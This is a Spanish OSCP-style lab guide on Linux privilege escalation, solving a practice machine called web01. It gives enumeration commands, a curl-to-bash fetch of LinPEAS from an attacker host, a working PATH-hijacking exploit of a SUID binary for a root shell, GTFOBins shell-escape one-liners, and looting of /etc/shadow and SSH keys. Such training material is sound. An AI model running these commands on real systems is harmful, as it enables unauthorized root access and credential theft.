# Guía 03 · Escalada de privilegios en Linux

Tienes shell como `webdev` en web01. Ahora, **root**. En la OSCP la escalada no viene guiada: enumeras, detectas el vector y lo explotas. Esta guía cubre la metodología y resuelve web01.

---

## Enumeración local sistemática

Primeros comandos siempre:
```bash
id ; sudo -l                     # ¿qué grupos? ¿qué puedo ejecutar como root?
uname -a ; cat /etc/os-release   # kernel y distro
cat /etc/passwd | grep -v nologin
```

Vectores a revisar (checklist OSCP):
```bash
# 1) sudo mal configurado
sudo -l

# 2) binarios SUID/SGID
find / -perm -4000 -type f 2>/dev/null      # SUID
find / -perm -2000 -type f 2>/dev/null      # SGID

# 3) capabilities
getcap -r / 2>/dev/null

# 4) tareas cron (scripts escribibles ejecutados por root)
cat /etc/crontab ; ls -la /etc/cron.*

# 5) credenciales en ficheros / historiales
grep -rniE 'password|secret|api[_-]?key' /opt /var/www /home 2>/dev/null
cat ~/.bash_history 2>/dev/null

# 6) ficheros/scripts escribibles que corre root
find / -writable -type f 2>/dev/null | grep -vE '^/proc|^/sys'

# 7) versión del kernel -> exploits (último recurso)
uname -r ; searchsploit linux kernel <version>
```

### Automatización
En un pentest real subes **LinPEAS**:
```bash
# en tu Kali:  python3 -m http.server 8000  (en la carpeta con linpeas.sh)
# en la víctima:
curl -s http://10.10.20.5:8000/linpeas.sh | bash
```
Para el examen, entender la enumeración manual de arriba es lo que cuenta.

---

## GTFOBins

[GTFOBins](https://gtfobins.github.io) documenta cómo abusar de binarios Unix con privilegios (SUID o vía `sudo`) para ejecutar comandos como root. Es tu referencia constante.

---

## Escalada en web01 → root (FLAG-WEB01-ROOT)

### Detección
```bash
find / -perm -4000 -type f 2>/dev/null
# ... /usr/local/bin/backup   <- SUID root no estándar
```
Investiga ese binario:
```bash
file /usr/local/bin/backup
strings /usr/local/bin/backup | grep -iE 'tar|cp|sh|system'
# aparece:  tar -czf /tmp/webroot-backup.tgz /opt/webapp
```
**Clave:** el binario es SUID root y llama a **`tar` SIN ruta absoluta**. `tar` se resuelve según tu variable **PATH** → **PATH hijacking**.

### Explotación (PATH hijacking)
Creas un `tar` malicioso, lo pones primero en el PATH y ejecutas el SUID:
```bash
cd /tmp
# nuestro "tar" falso: una shell de root
printf '#!/bin/bash\n/bin/bash -p\n' > /tmp/tar     # o: cat /root/flag.txt
chmod +x /tmp/tar

export PATH=/tmp:$PATH
/usr/local/bin/backup            # ejecuta NUESTRO tar como root
```
Como `backup` corre como root y `system()` busca `tar` en el PATH, se ejecuta tu script → **shell de root** (`bash -p` mantiene privilegios):
```bash
id                    # uid=0(root)
cat /root/flag.txt    # FLAG-WEB01-ROOT{...}
```

Variante directa (leer la flag sin shell):
```bash
printf '#!/bin/bash\ncat /root/flag.txt\n' > /tmp/tar; chmod +x /tmp/tar
PATH=/tmp:$PATH /usr/local/bin/backup
```

---

## Catálogo de técnicas (referencia)

| Vector | Detección | Explotación |
|--------|-----------|-------------|
| **sudo NOPASSWD** | `sudo -l` | GTFOBins del binario (ej. `tar`, `find`, `vim`, `python3`) |
| **SUID + ruta relativa** | `strings` del binario | **PATH hijacking** (este caso) |
| **SUID GTFOBins** | `find -perm -4000` | ej. `cp`, `nano`, `bash -p` |
| **Capabilities** | `getcap -r /` | ej. `python3 cap_setuid` → `os.setuid(0)` |
| **Cron escribible** | `cat /etc/crontab` | inyectar comando en el script |
| **Credenciales reusadas** | grep en configs | `su`, SSH a otra máquina |
| **Kernel exploit** | `uname -r` + searchsploit | compilar y ejecutar (último recurso) |

### Ejemplos GTFOBins rápidos (por si aparecen en el examen)
```bash
sudo find . -exec /bin/sh \; -quit          # sudo find
sudo vim -c ':!/bin/sh'                       # sudo vim
sudo python3 -c 'import os;os.system("/bin/bash")'   # sudo python3
# capability cap_setuid en python:
/usr/bin/python3 -c 'import os;os.setuid(0);os.system("/bin/bash")'
```

---

## Tras ser root: saqueo

```bash
cat /etc/shadow                       # hashes -> john/hashcat
find / -name id_rsa 2>/dev/null       # claves SSH
ip addr ; ip route                    # ¿otra red? (172.16.50.0/24 -> pivotar)
```
En web01, el saqueo confirma la **red interna 172.16.50.0/24** y ya tienes las credenciales `svc_web` del `domain.env`. Todo listo para pivotar.

➡️ [Guía 04 · Pivoting y Tunneling](04-pivoting-tunneling.md)
